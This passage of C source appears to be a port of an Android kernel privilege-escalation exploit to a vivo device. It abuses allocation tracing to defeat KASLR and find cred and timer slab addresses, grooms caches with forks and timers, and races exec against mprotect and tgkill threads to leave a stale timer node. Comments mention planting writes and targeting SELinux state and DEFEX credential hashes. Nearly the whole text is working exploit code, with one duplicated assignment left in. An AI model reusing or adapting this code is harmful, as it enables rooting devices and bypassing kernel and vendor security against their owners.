            if (cnt[j] > 0 && (best < 0 || cnt[j] > cnt[best]))
                best = j;
        if (best < 0)
            break;
        logf("[-]   observed call_site=%#llx low21=%#llx count=%d\n", key[best],
             key[best] & 0x1fffffULL, cnt[best]);
        cnt[best] = -1;
    }
    logf("[-] this kernel's text layout differs from the profile's; timer_site "
         "must be re-derived from this device's boot.img\n");
}

/*
 * vivo port: the exact call site of every cred_jar allocation.
 *
 * vivo's prepare_creds() calls the out-of-line kmem_cache_alloc() at
 * 0xffffffc0080e9620, so every cred allocation this kernel makes (fork,
 * exec, setuid, keyctl, ...) is traced with call_site = 0xffffffc0080e9624
 * (_RET_IP_ of the bl, i.e. the instruction right after it).  Only the low
 * 21 bits survive the KASLR slide, which makes this a slide-independent
 * fingerprint for "a cred was allocated here".
 */
#define CRED_SITE_LOW21 0xe9624ULL

/*
 * vivo port: call-site matching.
 *
 * The upstream filters call sites by their low 21 bits and documents that
 * this only works because "the 2 MB-aligned KASLR slide does not change"
 * low21 (docs/porting.md).  vivo's slide is 0x262640000, only 256 KB
 * aligned, so the low21 of the runtime site never equals the low21 of the
 * static site and every site filter rejects everything.
 *
 * Fix: compare the full runtime address.  Once calibration has produced a
 * slide, the runtime site is exactly static_site + slide, so an equality
 * test is exact and slide independent.  During the bootstrap pass (no slide
 * yet) accept any site congruent to the static address modulo one page.
 *
 * prepare_creds() calls the out-of-line kmem_cache_alloc() at
 * 0xffffffc0080e9620, so every cred allocation this kernel makes - fork,
 * exec, setuid, keyctl - carries call_site = 0xffffffc0080e9624.
 */
#define CRED_SITE_STATIC 0xffffffc0080e9624ULL



/*
 * vivo port: warm-cache drain for cred_jar.
 *
 * This kernel only records a slab allocation when the object comes from a
 * fresh slab, so a cache that still has free objects (cred_jar always does
 * on a running system) produces no record at all.  Fork a batch of children
 * that stay alive: each one owns a cred, which empties cred_jar's free
 * list, so the next cred allocation has to take a new slab and is recorded.
 */
#define DRAIN_MAX 192
static pid_t g_drain_pids[DRAIN_MAX];
static int g_drain_n;

static void drain_kill(void)
{
    for (int i = 0; i < g_drain_n; i++)
    {
        kill(g_drain_pids[i], SIGKILL);
        waitpid(g_drain_pids[i], NULL, 0);
    }
    g_drain_n = 0;
}

static int drain_cred_cache(int want)
{
    int made = 0;

    drain_kill();
    for (int i = 0; i < want && g_drain_n < DRAIN_MAX; i++)
    {
        pid_t k = fork();

        if (k < 0)
            break;
        if (k == 0)
        {
            for (;;)
                pause();
            _exit(0);
        }
        g_drain_pids[g_drain_n++] = k;
        made++;
    }
    logf("[cred] drained cred_jar with %d live children\n", made);
    return made;
}

/*
 * vivo port: force one cred allocation in our own context as a probe.
 *
 * setuid(0) fails with EPERM for the shell user, but the kernel allocates
 * the replacement cred before it checks permissions, so this produces a
 * cred_jar allocation with our pid and the prepare_creds() call site.  It
 * tells us whether cred allocations are recorded at all, with which sizes
 * and at which site - without touching any kernel memory.
 */
static void probe_cred_alloc(void)
{
    long r;

    errno = 0;
    r = syscall(SYS_setuid, 0);
    logf("[cred] probe setuid(0)=%ld errno=%d (forces one cred alloc)\n",
         r, r < 0 ? errno : 0);
}

static int site_congruent(unsigned long long site, unsigned long long st)
{
    if (site < st)
        return 0;
    return ((site - st) & 0xfffULL) == 0;
}

static int cred_pair_ok(unsigned long long rq, unsigned long long al)
{
    /*
     * vivo port 2: cred_jar sizing on this build.
     *
     * The BTF says sizeof(struct cred) = 0xb0 and SLAB_HWCACHE_ALIGN rounds
     * the slab object up to 0xc0.  Some vendor builds pad the cache request
     * to 0xb8 instead, and a vendor kernel may also swap the two trace
     * fields.  Accept every combination of the three sizes - the call site
     * and the pid are the real discriminators, not the size pair.
     */
    int a = (rq == 0xb0 || rq == 0xb8 || rq == 0xc0);
    int b = (al == 0xb0 || al == 0xb8 || al == 0xc0);

    return a && b;
}

/*
 * vivo port 2: the call site is the reliable discriminator.
 *
 * prepare_creds() is the only place that allocates a cred_jar object.  The
 * low 21 bits of its call site survive any KASLR slide, including a
 * negative one - the old "site >= static && page congruent" test rejected
 * every record when the kernel was mapped below its static base.
 */
static int cred_site_ok(unsigned long long site)
{
    unsigned long long low = site & 0x1fffffULL;

    if (g_cred_site_rt)
        return site == g_cred_site_rt;
    if (low == CRED_SITE_LOW21)
        return 1;
    /* the first 256 bytes of prepare_creds() (0xffffffc0080e9600 +) */
    if (low >= 0xe9600 && low < 0xe9700)
        return 1;
    /* same 4K page as the static site, for a positive slide */
    if (site >= CRED_SITE_STATIC && ((site - CRED_SITE_STATIC) & 0xfffULL) == 0)
        return 1;
    return 0;
}

static int scan_cred_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *site_out,
                            unsigned long long *ptr_out)
{
    int found = 0;
    int loose = 0;
    int loose_child = 0;
    unsigned long long loose_site = 0, loose_ptr = 0;
    unsigned long long child_site = 0, child_ptr = 0;

    for (size_t i = 16; i + 40 <= n; i += 4)
    {
        unsigned long long site, ptr, rq, al;
        unsigned rp = u32(b, i - 12);

        site = u64(b, i - 8);
        ptr = u64(b, i);
        if (!is_kernel_ptr(site) || !is_kernel_ptr(ptr))
            continue;
        rq = u64(b, i + ALLOC_PTR_TO_REQ);
        al = u64(b, i + ALLOC_PTR_TO_REQ + 8);
        if (!cred_site_ok(site))
            continue;
        if (rp != (unsigned)pid)
        {
            /* keep the first cred-site record of any process as a fallback */
            if (!loose)
            {
                loose_site = site;
                loose_ptr = ptr;
                loose = 1;
                logf("[cred] cred-site record site=%#llx low21=%#llx ptr=%#llx "
                     "req=%#llx alloc=%#llx pid=%u\n", site,
                     site & 0x1fffffULL, ptr, rq, al, rp);
            }
            continue;
        }
        /* the child own record wins over any foreign one */
        if (!loose_child)
        {
            loose_child = 1;
            child_site = site;
            child_ptr = ptr;
        }
        if (!cred_pair_ok(rq, al))
        {
            logf("[cred] child cred-site record with unexpected sizes "
                 "req=%#llx alloc=%#llx\n", rq, al);
            continue;
        }
        if (!found)
        {
            *site_out = site;
            *ptr_out = ptr;
        }
        found++;
    }
    if (!found && loose_child)
    {
        /*
         * The child own exec produced a cred allocation at the cred call
         * site, but its size pair was not one this build expected.  Take it
         * anyway: the cred cache was drained right before the fork, so this
         * is the cred the plant has to work with.
         */
        logf("[cred] fallback to the child own cred record: site=%#llx "
             "ptr=%#llx\n", child_site, child_ptr);
        *site_out = child_site;
        *ptr_out = child_ptr;
        found = 1;
    }
    if (!found && loose)
    {
        /*
         * The cred cache was drained right before the fork, so the only
         * cred_jar allocation in this window is the child's own exec.  Take
         * the call site on its own rather than coming home empty handed.
         */
        logf("[cred] fallback to call site only: site=%#llx ptr=%#llx\n",
             loose_site, loose_ptr);
        *site_out = loose_site;
        *ptr_out = loose_ptr;
        found = 1;
    }
    return found;
}

/*
 * vivo port: say what the capture window actually held.
 *
 * The stock build only prints "recs=0" when the child-pid filter comes up
 * empty, which cannot tell "the allocation was never traced" apart from
 * "it was traced but the filter did not match".  This walks the same buffer
 * and reports every cred-shaped record plus the histogram of all sizes, so
 * one run answers both questions.
 */
static void explain_cred_window(const unsigned char *b, size_t n, int pid)
{
    enum { MAXK = 48 };
    unsigned long long pair_r[64], pair_a[64];
    int pair_n[64], np = 0, total = 0, child = 0, shown = 0;

    for (size_t i = 16; i + 40 <= n; i += 4)
    {
        unsigned long long site, ptr, rq, al;
        unsigned rp = u32(b, i - 12);
        int k;

        site = u64(b, i - 8);
        ptr = u64(b, i);
        if (!is_kernel_ptr(site) || !is_kernel_ptr(ptr))
            continue;
        rq = u64(b, i + ALLOC_PTR_TO_REQ);
        al = u64(b, i + ALLOC_PTR_TO_REQ + 8);
        /*
         * vivo port 2: every record that belongs to the child is printed,
         * even when its sizes are not cred shaped.  That is the answer to
         * "the strict filter found nothing": it shows the call site, the
         * sizes and the pointer the kernel really recorded.
         */
        if ((int)rp == pid)
        {
            child++;
            if (shown < 32)
            {
                logf("[cred-diag] child-rec site=%#llx low21=%#llx ptr=%#llx "
                     "req=%#llx alloc=%#llx%s\n", site, site & 0x1fffffULL,
                     ptr, rq, al,
                     (site & 0x1fffffULL) == CRED_SITE_LOW21 ? " <cred-site>" : "");
                shown++;
            }
        }
        if (!al || al < rq)
            continue;
        total++;
        for (k = 0; k < np; k++)
            if (pair_r[k] == rq && pair_a[k] == al)
                break;
        if (k == np && np < 64)
        {
            pair_r[np] = rq;
            pair_a[np] = al;
            pair_n[np] = 0;
            np++;
        }
        if (k < 64)
            pair_n[k]++;
        /*
         * Print the interesting ones: the exact cred call site, and any
         * record whose size is one of the cred sizes.
         */
        if (shown < 32 &&
            ((site & 0x1fffffULL) == CRED_SITE_LOW21 ||
             rq == CRED_REQ || al == CRED_REQ ||
             rq == CRED_ALLOC || al == CRED_ALLOC))
        {
            logf("[cred-diag] pid=%u site=%#llx ptr=%#llx req=%#llx alloc=%#llx%s\n",
                 rp, site, ptr, rq, al,
                 (site & 0x1fffffULL) == CRED_SITE_LOW21 ? " <cred-site>" : "");
            shown++;
        }
    }
    logf("[cred-diag] window=%zu bytes records=%d child_pid=%d child_records=%d "
         "cred_site_low21=%#llx\n", n, total, pid, child, CRED_SITE_LOW21);
    for (int k = 0; k < np && k < 20; k++)
        logf("[cred-diag] pair req=%#llx alloc=%#llx count=%d\n",
             pair_r[k], pair_a[k], pair_n[k]);
}

static int scan_task_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *out)
{
    int found = 0;

    for (size_t i = 8; i + 40 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        if ((site & 0x1fffffULL) != COPY_PROCESS_LOW21)
            continue;
        ptr = u64(b, i + 8);
        req = u64(b, i + ALLOC_REQ_OFF);
        alloc = u64(b, i + ALLOC_REQ_OFF + 8);
        if (!is_kernel_ptr(ptr))
            continue;
        /*
         * task_alloc_bytes is the factory-Image value (BTF sizeof(task_struct)
         * + dup_task_struct padding); the scanner also takes the sizes that
         * real firmware asks for.  task_struct_cachep rounds 0x1440 to 0x1640
         * on the 6.12 blazer build, and the November 2026 6.1 firmware boots
         * with android_arch_task_struct_size=784 on the cmdline (verified on
         * the lynx device: dup_task_struct records bytes_req=5584 = 0x12c0 +
         * 0x310, slabinfo object_size 5632), so the vendor extension shifts
         * the request by 0x310.  QEMU, which boots the Image without the
         * parameter, still matches 0x12c0.
         */
        if (req != TASK_ALLOC_BYTES && alloc != TASK_ALLOC_BYTES &&
            req != TASK_ALLOC_BYTES + 0x310 &&
            alloc != TASK_ALLOC_BYTES + 0x310 &&
            req != 0x1640 && alloc != 0x1640)
            continue;
        *out = ptr;
        found++;
    }
    return found;
}



struct page_pair
{
    unsigned long long pfn;
    unsigned alloc_type, free_type, hits;
};

/*
 * Page event ids are assigned at boot and the tracefs metadata is root-only.
 * Allocate/free anonymous pages and pair the same pfn: first alloc, then free.
 */
static int discover_page_types(unsigned char *raw)
{
    struct page_pair pairs[2048];
    int np = 0, me = getpid();
    size_t len = 1024 * PAGE;
    unsigned char *m;
    long n;

    trace_stop();
    wr(TR "/trace", "\n");
    for (int c = 0; c < 8; c++)
        drain_cpu(c);
    trace_start();
    m = mmap(NULL, len, PROT_READ | PROT_WRITE,
             MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (m == MAP_FAILED)
    {
        trace_stop();
        return -1;
    }
    for (size_t i = 0; i < len; i += PAGE)
        m[i] = 1;
    munmap(m, len);
    usleep(30000);
    trace_stop();

    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return -1;
    for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
    {
        unsigned long long pfn = u64(raw, i);
        unsigned order, type;

        if (pfn >= (1ULL << 26))
            continue;
        order = u32(raw, i + 8);
        if (order > 10)
            continue;
        if (u32(raw, i - 4) != (unsigned)me)
            continue;
        type = u32(raw, i - 8) & 0xffff;
        if (!type || type > 1024)
            continue;
        for (int k = 0; k < np; k++)
        {
            if (pairs[k].pfn == pfn)
            {
                if (!pairs[k].alloc_type)
                    pairs[k].alloc_type = type;
                else if (!pairs[k].free_type)
                    pairs[k].free_type = type;
                pairs[k].hits++;
                goto next;
            }
        }
        if (np < 2048)
        {
            pairs[np].pfn = pfn;
            pairs[np].alloc_type = type;
            /* A pfn whose free record never lands inside the capture window
             * must stay ineligible for selection.  Without this, free_type
             * holds stack garbage, the `alloc_type != free_type` test passes,
             * and the garbage is reported as page_free -- which leaves
             * scan_reclaim() watching an event that never fires. */
            pairs[np].free_type = 0;
            pairs[np].hits = 1;
            np++;
        }
    next:;
    }

    {
        struct page_pair *best = NULL;

        for (int k = 0; k < np; k++)
            if (pairs[k].alloc_type && pairs[k].free_type &&
                pairs[k].alloc_type != pairs[k].free_type &&
                (!best || pairs[k].hits > best->hits))
                best = &pairs[k];
        if (!best)
        {
            logf("[-] page event ids not found (records=%zu pairs=%d)\n",
                 (size_t)n, np);
            return -1;
        }
        g_t_page_alloc = best->alloc_type;
        g_t_page_free = best->free_type;
    }
    logf("[ids] page_alloc=%u page_free=%u pairs=%d\n",
         g_t_page_alloc, g_t_page_free, np);
    return 0;
}

/*
 * Vote the linear-map base from the target's timer slabs and same-PID
 * slab-order page_alloc pfns.  Partial-slab pairings are noise; the true
 * base wins by roughly one vote per slab.
 */
struct base_slot
{
    unsigned long long key;
    int cnt;
};

static unsigned long long plant_base(const unsigned char *b, size_t n, int pid,
                                     const unsigned long long *ptrs, int nrec,
                                     int *out_slabs, int *out_pfns)
{
    enum
    {
        MAXS = 256,
        MAXP = 512,
        HBITS = 16,
        HSIZE = 1 << HBITS
    };
    unsigned long long slabs[MAXS], pfns[MAXP];
    static struct base_slot tab[HSIZE];
    int ns = 0, np = 0;
    unsigned long long best_base = 0, best_cnt = 0;

    memset(tab, 0, sizeof(tab));
    for (int i = 0; i < nrec && ns < MAXS; i++)
    {
        unsigned long long s = ptrs[i] & SLAB_MASK;
        int dup = 0;

        for (int j = 0; j < ns; j++)
            if (slabs[j] == s)
            {
                dup = 1;
                break;
            }
        if (!dup)
            slabs[ns++] = s;
    }
    for (size_t i = 16; i + 12 <= n && np < MAXP; i += 4)
    {
        unsigned long long pfn = u64(b, i);
        int dup = 0;

        if (pfn >= (1ULL << 26) || (int)u32(b, i + 8) != (int)SLAB_ORDER ||
            u32(b, i - 4) != (unsigned)pid ||
            (u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        for (int j = 0; j < np; j++)
            if (pfns[j] == pfn)
            {
                dup = 1;
                break;
            }
        if (!dup)
            pfns[np++] = pfn;
    }
    for (int i = 0; i < ns; i++)
    {
        for (int j = 0; j < np; j++)
        {
            unsigned long long base = slabs[i] - (pfns[j] << PAGE_SHIFT);
            unsigned h = (unsigned)((base >> PAGE_SHIFT) * 2654435761u) &
                         (HSIZE - 1);

            for (int k = 0; k < 64; k++, h = (h + 1) & (HSIZE - 1))
            {
                if (!tab[h].key)
                {
                    tab[h].key = base;
                    tab[h].cnt = 1;
                    break;
                }
                if (tab[h].key == base)
                {
                    tab[h].cnt++;
                    break;
                }
            }
        }
    }
    for (int i = 0; i < HSIZE; i++)
        if (tab[i].key && (unsigned long long)tab[i].cnt > best_cnt)
        {
            best_cnt = tab[i].cnt;
            best_base = tab[i].key;
        }
    *out_slabs = ns;
    *out_pfns = np;
    return best_cnt >= 8 ? best_base : 0;
}

/*
 * Vote the linear-map base for one candidate slab geometry.  The configured
 * slab_order/slab_size is only a profile hint: SLUB derives the real order
 * from the device's possible-CPU count, so a phone can differ from the QEMU
 * boot used to validate the profile even on the same kernel.  calibrate_base()
 * runs this for each order and keeps the geometry with the strongest vote.
 */
static unsigned long long vote_base(const unsigned char *b, size_t n, int pid,
                                    const unsigned long long *ptrs, int nrec,
                                    unsigned order, unsigned long long size,
                                    unsigned long long *out_count)
{
    unsigned long long hist[64] = {0}, hcnt[64] = {0};
    unsigned long long recent[64];
    unsigned long long mask = ~(size - 1);
    unsigned long long best = 0, bestc = 0;
    int hc = 0, rn = 0;

    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        unsigned long long pfn = u64(b, i);

        if (pfn >= (1ULL << 26) || (int)u32(b, i + 8) != (int)order ||
            u32(b, i - 4) != (unsigned)pid ||
            (u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        if (rn == 64)
            memmove(recent, recent + 1, 63 * sizeof(recent[0])), rn--;
        recent[rn++] = pfn;
    }
    for (int i = 0; i < nrec; i++)
    {
        unsigned long long slab = ptrs[i] & mask;

        for (int j = 0; j < rn; j++)
        {
            unsigned long long base = slab - (recent[j] << PAGE_SHIFT);
            int f = 0;

            for (int k = 0; k < hc; k++)
                if (hist[k] == base)
                {
                    hcnt[k]++;
                    f = 1;
                    break;
                }
            /*
             * A candidate that does not fit must still be counted: the
             * previous version dropped every vote past the 64th distinct
             * key, so on a busy allocator the true base (which arrives
             * early, from the dense run of *this* slab) could lose to a
             * spurious key that kept getting recounts.  Evict the weakest
             * entry instead of ignoring the vote.
             */
            if (!f)
            {
                if (hc < 64)
                {
                    hist[hc] = base;
                    hcnt[hc] = 1;
                    hc++;
                }
                else
                {
                    int min_k = 0;

                    for (int k = 1; k < hc; k++)
                        if (hcnt[k] < hcnt[min_k])
                            min_k = k;
                    if (hcnt[min_k] == 1)
                        continue; /* nothing worth evicting */
                    hist[min_k] = base;
                    hcnt[min_k] = 1;
                }
            }
        }
    }
    for (int k = 0; k < hc; k++)
        if (hcnt[k] > bestc)
        {
            bestc = hcnt[k];
            best = hist[k];
        }
    *out_count = bestc;
    return best;
}

static unsigned long long calibrate_base(unsigned char *raw)
{
    unsigned long long ptrs[512];
    unsigned long long site0 = 0;
    int made = 0, me = getpid();
    long n;
    long free_objs = slab_free_objects();

    /*
     * Fill every object SLUB is already holding before the measured burst.
     *
     * The base vote pairs a timer slab with the mm_page_alloc that created
     * it, so it can only see slabs allocated *during* the window.  A warm
     * cache breaks that: after any earlier exploit run, posix_timers_cache
     * has free objects in existing slabs, so timer_create() hands those out
     * and SLUB allocates nothing.  The vote then sees only the handful of
     * pages that happen to be needed, which on this device is the classic
     * `count=31 order=0` (one 8K slab's worth of allocations still produced
     * a few 4K page events), instead of the `count=483 order=1` a cold
     * cache gives.  Consuming the free objects first restores the cold
     * profile, so the order that wins is the real one.
     *
     * The throwaway timers are never deleted: their objects stay owned by
     * this process for the rest of the run, which is exactly what the
     * exploit wants anyway (it pre-fills 4096 more later).
     */
    if (free_objs > 0 && free_objs < 1 << 20)
    {
        timer_t *drain = calloc((size_t)free_objs + 8, sizeof(*drain));
        int n_d = 0;

        if (drain)
        {
            struct sigevent ev;

            memset(&ev, 0, sizeof(ev));
            ev.sigev_notify = SIGEV_NONE;
            for (long i = 0; i < free_objs + 8; i++)
            {
                if (timer_create(CLOCK_MONOTONIC, &ev, &drain[n_d]))
                    break;
                n_d++;
            }
            logf("[base] drained %d free timers (slab free was %ld)\n", n_d,
                 free_objs);
            /* Keep the array: the objects must stay allocated, so it is
             * deliberately not freed. */
        }
    }

    trace_start();
    for (int i = 0; i < 512; i++)
    {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return 0;

    {
        int c = scan_timer_allocs(raw, (size_t)n, me, ptrs, 512, &site0);
        unsigned long long best = 0, bestc = 0;
        unsigned best_order = SLAB_ORDER;
        unsigned long long best_size = SLAB_SIZE;
        unsigned si_order = 0;
        unsigned long si_size = 0, si_obj = 0, si_per = 0;
        int have_si = slabinfo_geometry(&si_order, &si_size, &si_obj,
                                        &si_per) == 0;

        if (c == 0)
            explain_timer_scan(raw, (size_t)n, me);

        /*
         * /proc/slabinfo is authoritative when it is readable: pagesperslab
         * states the SLUB order outright, while the vote below only infers
         * it and has been observed to lock onto the wrong exponent (order 0
         * on a 31-object order-1 slab), which silently shifts every offset
         * by half a slab.  Use it directly and keep the vote for the case
         * where slabinfo is not readable.
         */
        if (have_si && si_size && si_order <= 3)
        {
            if ((unsigned long long)si_size != SLAB_SIZE ||
                si_order != (unsigned)SLAB_ORDER)
            {
                logf("[!] slab geometry mismatch: conf order=%u size=%#llx, "
                     "slabinfo order=%u size=%#lx (obj=%lu per=%lu); "
                     "using slabinfo geometry\n",
                     SLAB_ORDER, (unsigned long long)SLAB_SIZE, si_order,
                     si_size, si_obj, si_per);
                g_cfg.slab_order = si_order;
                g_cfg.slab_size = si_size;
            }
            else
                logf("[+] slab geometry confirmed by slabinfo: order=%u "
                     "size=%#lx obj=%lu per=%lu\n", si_order, si_size,
                     si_obj, si_per);
            best_order = si_order;
            best_size = si_size;
        }
        if (have_si && si_obj && si_obj != (unsigned long)TIMER_ALLOC)
            logf("[!] posix_timers_cache objsize=%lu but conf timer_alloc="
                 "%#llx; the profile is wrong for this kernel\n", si_obj,
                 (unsigned long long)TIMER_ALLOC);
        /*
         * No slabinfo: derive the order from the captured addresses instead
         * of trusting a vote.  This keeps the run working when userspace
         * leaves the file 0400 or another access-chain link denies shell.
         */
        if (!have_si && c > 0)
        {
            unsigned d_order = derive_order_from_ptrs(ptrs, c, TIMER_ALLOC);
            unsigned long long d_size =
                (unsigned long long)PAGE << d_order;

            if (d_order != (unsigned)SLAB_ORDER)
                logf("[!] slabinfo unreadable; address periodicity says "
                     "order=%u size=%#llx, conf says order=%u size=%#llx; "
                     "using the derived geometry\n", d_order, d_size,
                     SLAB_ORDER, (unsigned long long)SLAB_SIZE);
            else
                logf("[+] slabinfo unreadable; address periodicity confirms "
                     "order=%u size=%#llx\n", d_order, d_size);
            g_cfg.slab_order = d_order;
            g_cfg.slab_size = d_size;
            best_order = d_order;
            best_size = d_size;
        }

        for (unsigned order = 0; order <= 3; order++)
        {
            unsigned long long size = (unsigned long long)PAGE << order;
            unsigned long long cnt = 0;
            unsigned long long base = vote_base(raw, (size_t)n, me, ptrs, c,
                                                order, size, &cnt);

            /*
             * With slabinfo in hand, only accept the vote for the real
             * geometry; a stronger vote for another order is the very
             * mistake this guard exists to reject.
             */
            if (have_si && si_size && order != si_order)
                continue;
            if (cnt > bestc)
            {
                best = base;
                bestc = cnt;
                best_order = order;
                best_size = size;
            }
        }
        /*
         * Fall back to a vote on *any* order when the real geometry produced
         * none.  This happens if the drain above could not force new slabs
         * (a very small or very full cache): the geometry stays whatever
         * slabinfo said, and only the linear-map base is borrowed from
         * another order's pairing.  The base is a property of the direct map,
         * not of the slab, so a base voted at the wrong order is still the
         * right base once a slab was matched at all; using it is strictly
         * better than failing calibration and never reaching a plant.
         */
        if (bestc < 4 && have_si)
        {
            for (unsigned order = 0; order <= 3; order++)
            {
                unsigned long long size = (unsigned long long)PAGE << order;
                unsigned long long cnt = 0;
                unsigned long long base =
                    vote_base(raw, (size_t)n, me, ptrs, c, order, size, &cnt);
                int agree = 0;

                if (cnt <= bestc)
                    continue;
                if (!(have_si && si_size) || order == si_order)
                    agree = 1;
                if (!agree)
                    logf("[!] base fallback: order=%u votes=%llu while the "
                         "real slab order is %u; using the base only\n",
                         order, cnt, si_order);
                best = base;
                bestc = cnt;
            }
        }
        if (best < LINEAR_MIN || best > LINEAR_MAX)
            bestc = 0;
        if (!have_si && bestc >= 4 &&
            (best_order != SLAB_ORDER || best_size != SLAB_SIZE))
        {
            logf("[!] slab geometry mismatch: conf order=%u size=%#llx, "
                 "vote order=%u size=%#llx; using voted geometry\n",
                 SLAB_ORDER, (unsigned long long)SLAB_SIZE, best_order,
                 best_size);
            g_cfg.slab_order = best_order;
            g_cfg.slab_size = best_size;
        }
        logf("[base] made=%d site=%#llx slide=%#llx best=%#llx count=%llu "
             "order=%u size=%#llx\n",
             made, site0, site0 ? site0 - STATIC_TIMER_SITE : 0, best, bestc,
             best_order, best_size);
        /*
         * The base is a physical-page anchor, not just a diagnostic: when
         * pair_slab_pfn() finds no positional page, run_plant() derives the
         * victim pfn as (V - g_base) >> PAGE_SHIFT and writes there.  A vote
         * of 1..3 pairs cannot be told apart from a coincidental (slab, page)
         * pairing, so a slabinfo-confirmed geometry does NOT make such a base
         * safe to use -- only the geometry is confirmed, never the pairing.
         * Fail calibration instead; plant_base() (floor 8) recomputes the base
         * from the real capture on every plant and is the path that is meant
         * to survive a warm cache.
         */
        if (bestc < 4)
            return 0;
        /*
         * The fake endgame resolves symbols by slide before its first plant
         * (DEFEX creds_hash, selinux_state), so the slide has to exist here.
         * run_plant() recomputes it from the site it captures, which stays
         * authoritative per write; this is only the pre-plant value.
         */
        if (site0)
        {
            g_slide = site0 - STATIC_TIMER_SITE;
    g_timer_site_rt = STATIC_TIMER_SITE + g_slide;
    g_cred_site_rt = CRED_SITE_STATIC + g_slide;
            g_timer_site_rt = STATIC_TIMER_SITE + g_slide;
            g_cred_site_rt = CRED_SITE_STATIC + g_slide;
            logf("[+] runtime sites: timer=%#llx cred=%#llx (slide=%#llx)\n",
                 g_timer_site_rt, g_cred_site_rt, g_slide);
        }
        return best;
    }
}

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

static timer_t *g_prefill;

static void prefill_timers(int n)
{
    struct sigevent ev;

    g_prefill = calloc((size_t)n, sizeof(*g_prefill));
    if (!g_prefill)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n; i++)
    {
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]))
            break;
    }
}

static int prepare_fragmented_range(void)
{
    size_t len = (size_t)VMA_COUNT * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "vma-page", 1);
    void *base;
    if (fd < 0 || ftruncate(fd, PAGE))
        return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED)
        return -1;
    for (unsigned long i = 0; i < VMA_COUNT; i++)
    {
        void *want = (char *)base + i * PAGE;
        if (mmap(want, PAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != want)
            return -1;
    }
    close(fd);
    g_frag_base = base;
    g_frag_len = len;
    return 0;
}

static int locker_fn(void *x)
{
    int prot = PROT_NONE;
    unsigned slot = (unsigned)atomic_fetch_add(&g_locker_cpu, 1);
    (void)x;
    pin(slot ? 3 : 1);
    while (!atomic_load(&g_go))
        sched_yield();
    atomic_fetch_add(&g_locker_started, 1);
    while (!atomic_load(&g_stop))
    {
        syscall(SYS_mprotect, g_frag_base, g_frag_len, prot);
        prot = prot == PROT_NONE ? PROT_READ : PROT_NONE;
    }
    _exit(0);
}
static int killer_fn(void *x)
{
    int tid, tgid;
    (void)x;
    pin(2);
    while (!(tid = atomic_load(&g_exec_tid)))
        sched_yield();
    tgid = atomic_load(&g_target_tgid);
    for (;;)
    {
        long r = syscall(SYS_tgkill, tgid, tid, 0);
        if (r < 0 && errno == ESRCH)
            break;
        sched_yield();
    }
    syscall(SYS_tgkill, tgid, tgid, SIGKILL);
    atomic_store(&g_stop, 1);
    _exit(0);
}
static int spawn_vm_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HELPER_STACK, CLONE_VM | SIGCHLD, NULL);
    if (p < 0)
        munmap(st, HELPER_STACK);
    return p;
}

static void *exec_thread(void *x)
{
    struct sigevent ev_none, ev_victim;
    struct itimerspec dormant;
    char b = 'R', ack;
    char *const argv[] = {(char *)"", NULL};
    char *const envp[] = {NULL};
    (void)x;
    pin(2);
    prctl(PR_SET_NAME, "yexec", 0, 0, 0);
    memset(&ev_none, 0, sizeof(ev_none));
    ev_none.sigev_notify = SIGEV_NONE;
    memset(&ev_victim, 0, sizeof(ev_victim));
    ev_victim.sigev_notify = SIGEV_SIGNAL;
    ev_victim.sigev_signo = SIGRTMIN;
    memset(&dormant, 0, sizeof(dormant));
    dormant.it_value.tv_sec = 3600;

    if (write(g_ready_w, &b, 1) != 1)
        _exit(117);
    if (read(g_ack_r, &ack, 1) != 1)
        _exit(118);

    for (int i = 0; i < NTIMERS; i++)
    {
        timer_t t;
        struct sigevent *e = (i == VICTIM_IDX) ? &ev_victim : &ev_none;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, e, &t))
            _exit(120);
        if (i == VICTIM_IDX && !g_probe &&
            timer_settime(t, 0, &dormant, NULL))
            _exit(121);
    }
    {
        int tid = (int)syscall(SYS_gettid);
        atomic_store(&g_exec_tid, tid);
        if (write(g_tid_w, &tid, sizeof(tid)) != sizeof(tid))
            _exit(122);
    }
    /* Keep the target paused until the parent has captured V and armed the
     * spray; the free still has not happened at this point. */
    if (g_timer_go_r >= 0)
    {
        char tgo;

        if (read(g_timer_go_r, &tgo, 1) != 1)
            _exit(124);
    }
    atomic_store(&g_go, 1);
    while (atomic_load(&g_locker_started) < LOCKERS)
        sched_yield();
    for (volatile unsigned long i = 0; i < 5000000UL; i++)
        __asm__ volatile("" ::: "memory");
    execve("/proc/self/exe", argv, envp);
    _exit(123);
}

/*
 * v16: freezer support.  SIGUSR1 drops the fragmented address range
 * (VMA_COUNT pages) so the pages and their swap entries go back to the
 * kernel instead of staying attached to the process.  The helpers
 * share the target's mm, so only they leave here: the target itself
 * has to stay, its timer tree still holds the stale node.
 */
